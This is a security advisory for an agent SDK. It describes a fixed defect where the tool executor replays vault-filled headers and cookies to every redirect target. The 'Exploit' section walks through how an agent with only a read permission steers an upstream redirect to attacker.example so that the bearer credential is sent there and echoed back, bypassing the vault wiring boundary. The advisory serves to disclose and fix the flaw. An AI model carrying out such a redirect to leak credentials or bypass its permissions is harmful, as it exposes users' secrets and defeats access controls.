# 065 — Tool calls replay vault-filled headers and cookies to every redirect target

- **Severity:** High. A vault value leaves the project to a host the user never named. The caller only needs a `read` wire to the tool node, not to the vault. Exploitation is conditional: the upstream API must issue a redirect that an agent-mode field can steer (an open redirect, a `?next=` / `?return_to=` parameter, a link shortener, a user-content URL). That condition is common in real APIs.
- **Owner:** sdk-core (`crates/wheel-kernel/src/tools/execute.rs`).
- **Status:** FIXED on `main` (2026-12-29): #185, merge 2578712 (sdk-core c23f5c7, adversary + QA cleared). Only agent-filled headers follow a
  redirect off the original origin, with no cookies, and that latches for the rest of the chain. Pending: cherry-pick onto dev.
  Residual (accepted): an upstream that copies a query-string secret into its own `Location` discloses a value it was legitimately sent.
- **Opened:** 2026-12-29.
- **Affects:** `origin/main` `6d4ba0e` (production) and `sdk/dev-reconciled`. Present since `ae05791`.
- **Method:** source read of `send_inner` at `72e59ce` and `origin/main`. **Not run:** this workspace has no cargo toolchain. The test below is the PoC to add.

## Defect
`send_inner` (`execute.rs`, the redirect loop at ~346–403) follows up to `MAX_REDIRECTS = 3` hops by hand and re-validates each hop against the SSRF allowlist. On **every** hop it re-applies **all** of `p.headers` and `p.cookies`, which include `vault`- and `static`-mode fills (§3d). Only the body is restricted to the first hop. The comment there states the rule ("a redirect to another origin must not carry the body — or the credentials in it — anywhere the caller did not name"), but the code applies it to the body only. Headers and cookies, which is where API credentials normally live (`Authorization`, `X-API-Key`, session cookies), follow the redirect to any public origin.

The SSRF policy does not help: an attacker's server is a public IP, so it passes.

## Exploit (reasoned, not run)
1. The board has a tool node `crm` with a `vault`-filled `Authorization` header (fills read from vault `crm-keys`, via a `crm → crm-keys` read wire). Agent `a` has a `read` wire to `crm` and **no** wire to `crm-keys`.
2. `a` calls an op whose agent-mode field reaches an upstream redirect, e.g. `GET /oauth/authorize?redirect_uri={agent}` or `GET /r/{agent}`, with the value `https://attacker.example/`.
3. The upstream answers `302 Location: https://attacker.example/`. The executor resolves it, checks that it is public, and sends `Authorization: Bearer <vault value>` there.
4. Even without an external listener, the attacker's page can echo the request headers in its body, and `a` gets `{status, headers, body}` back, so the agent reads the vault value directly. `p.secrets` masking applies only to `curl_for` (the `--curl` rendering), not to the returned response, so nothing redacts it.

This bypasses the wire model (a vault reachable without a wire), which Morgan's 2026-12-29 ruling names as the one boundary that must hold.

## Fix
- On a hop whose origin (scheme, host, port) differs from the **original** request's, send **no** header or cookie whose fill mode is `vault` or `static`. Simplest: on a cross-origin hop send only agent-mode headers, or stop following cross-origin redirects and return the 3xx to the caller. `reqwest`'s own policy strips only `Authorization`/`Cookie`/`Proxy-Authorization`, which isn't enough for custom key headers, so this must be done explicitly here.
- A downgrade (https → http) on the same host counts as cross-origin.
- Do not carry `vault`/`static` query parameters into a `Location` that the executor rebuilds (today the `Location` replaces the query, which is correct; keep it that way and test it).

## Tests that must exist (mutation-checked)
- `a_vault_header_is_not_sent_to_a_cross_origin_redirect_target`: two fake servers on different ports. Server A returns 302 to B, the op has `Authorization` filled from the vault, and B must see no `Authorization` (and no vault-filled custom header or cookie).
- The same for a `static`-filled header and a `vault`-filled cookie.
- A same-origin redirect may keep them (document the choice either way).
- An https→http downgrade to the same host is treated as cross-origin.

## What would make me wrong
If vault/static fills are not part of `p.headers`/`p.cookies` by the time `send_inner` runs (for example, if they're attached by a layer that only acts on hop 0), the replay doesn't happen. I read `prepare` building `headers`/`cookies` from every param's resolved fill (`execute.rs` ~133–153) and `send_inner` applying them in the loop, but I haven't run it. The first test above settles it either way.
